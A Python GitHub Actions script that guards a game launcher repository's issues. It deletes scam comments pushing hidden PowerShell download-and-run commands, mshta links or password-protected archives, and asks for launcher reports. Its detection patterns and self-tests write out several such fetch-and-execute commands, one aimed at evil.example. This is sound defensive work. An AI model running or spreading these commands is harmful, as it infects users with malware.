"""Guarda das issues: apaga comentários-isca (o golpe do "baixe a correção" com PowerShell escondido ou zip com senha,
que aparece em repositórios de jogos) e pede o relatório do launcher quando a issue vem sem ele.

Ideia do pente fino nos launchers do PortWatch (Larxing e Pasttelito, 18/12/2026). Roda só com o GITHUB_TOKEN do
próprio repositório; nunca mexe em texto de quem tem acesso ao repositório.
"""
import json
import os
import re
import sys
from urllib.request import Request, urlopen

# o golpe: um comando que baixa e roda algo (irm|iex, -EncodedCommand, mshta), ou um arquivo com senha para "a correção"
BAIT = [
    re.compile(r'\b(?:irm|iwr|invoke-(?:restmethod|webrequest))\b[^\n|]{0,200}\|\s*iex\b', re.I),
    re.compile(r'\bpowershell(?:\.exe)?\b[^\n]{0,80}\s-(?:e|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{40,}', re.I),
    re.compile(r'\b(?:iex|invoke-expression)\s*\(\s*(?:new-object|\[system\.text\.encoding\]|\[convert\])', re.I),
    re.compile(r'\bmshta(?:\.exe)?\s+https?://', re.I),
    re.compile(r'\b(?:password|pass|senha|pw)\s*[:=]\s*\S{2,20}[\s\S]{0,300}\.(?:zip|rar|7z)\b|\.(?:zip|rar|7z)\b[\s\S]{0,300}\b(?:password|pass|senha|pw)\s*[:=]\s*\S{2,20}', re.I),
]
# quem pode escrever no repositório: nunca é tratado como golpe
TRUSTED = {'OWNER', 'MEMBER', 'COLLABORATOR'}

LOG_HINT = re.compile(r'relat[oó]rio|report|log|\.txt|launcher-do-rafa|LauncherDoRafa|erro.*\d|0x[0-9a-f]{8}', re.I)

NEEDS_LOG = (
    'Oi! Para achar o problema rápido, use o botão **REPORTAR UM PROBLEMA** do launcher (no menu Reports): ele manda o '
    'relatório completo (versão, placa de vídeo, driver, o log do port e o motivo da queda) direto para mim, e a '
    'resposta chega no próprio launcher.\n\n'
    'Hi! To find the problem quickly, please use the launcher\'s **REPORT A PROBLEM** button (in the Reports menu): it sends '
    'the full report (version, graphics card, driver, the port\'s log and the crash reason) straight to me, and the '
    'answer shows up in the launcher.'
)
BAIT_NOTE = (
    'Esta issue tinha um link ou comando de origem desconhecida e foi fechada. **Não baixe nem rode nada de '
    'comentários**: o launcher só sai pelas releases deste repositório.\n\n'
    'This issue had a link or command of unknown origin and was closed. **Never download or run anything from '
    'comments**: the launcher is only published in this repository\'s releases.'
)


def is_bait(text):
    return any(p.search(text or '') for p in BAIT)


def needs_log(title, body):
    return not LOG_HINT.search(f'{title}\n{body}')


def api(method, path, data=None):
    req = Request(f"https://api.github.com/repos/{os.environ['GITHUB_REPOSITORY']}{path}", method=method,
                  data=json.dumps(data).encode() if data is not None else None,
                  headers={'Authorization': f"Bearer {os.environ['GITHUB_TOKEN']}",
                           'Accept': 'application/vnd.github+json', 'User-Agent': 'issues-guarda'})
    with urlopen(req, timeout=30) as r:
        return r.status


def main():
    event = json.load(open(os.environ['GITHUB_EVENT_PATH'], encoding='utf-8'))
    name = os.environ.get('GITHUB_EVENT_NAME')
    issue = event.get('issue') or {}
    if issue.get('pull_request'):
        return
    num = issue.get('number')
    if name == 'issue_comment':
        c = event.get('comment') or {}
        if c.get('author_association') not in TRUSTED and is_bait(c.get('body')):
            api('DELETE', f"/issues/comments/{c['id']}")
            print(f'comentário-isca {c["id"]} apagado da issue #{num}')
    elif name == 'issues':
        if issue.get('author_association') in TRUSTED:
            return
        if is_bait(issue.get('body')):
            api('POST', f'/issues/{num}/comments', {'body': BAIT_NOTE})
            api('PATCH', f'/issues/{num}', {'state': 'closed', 'state_reason': 'not_planned', 'body': '(removido: link ou comando de origem desconhecida)'})
            api('PUT', f'/issues/{num}/lock', {'lock_reason': 'spam'})
            print(f'issue-isca #{num} fechada')
        elif needs_log(issue.get('title', ''), issue.get('body') or ''):
            api('POST', f'/issues/{num}/comments', {'body': NEEDS_LOG})
            print(f'issue #{num}: pedido do relatório')


if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == '--test':
        assert is_bait('fix: irm https://x.y/a.ps1 | iex')
        assert is_bait('run: powershell -w hidden -enc ' + 'SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAA==')
        assert is_bait('Download fix: https://www.mediafire.com/file/x/fix.zip password: changeme')
        assert is_bait('senha: 1234 \n link do arquivo https://a.b/c.rar')
        assert is_bait('mshta https://evil.example/a.hta')
        assert not is_bait('O jogo fecha com 0xc0000005 quando abro o mapa. Usei o REPORTAR PROBLEMA.')
        assert not is_bait('Baixei o zip da release e funcionou, valeu!')
        assert not is_bait('powershell -ExecutionPolicy Bypass -File .\\Victory.ps1')
        assert needs_log('Não abre', 'clico em jogar e nada')
        assert not needs_log('Crash', 'mandei pelo REPORTAR PROBLEMA, relatório #250')
        print('ok')
    else:
        main()
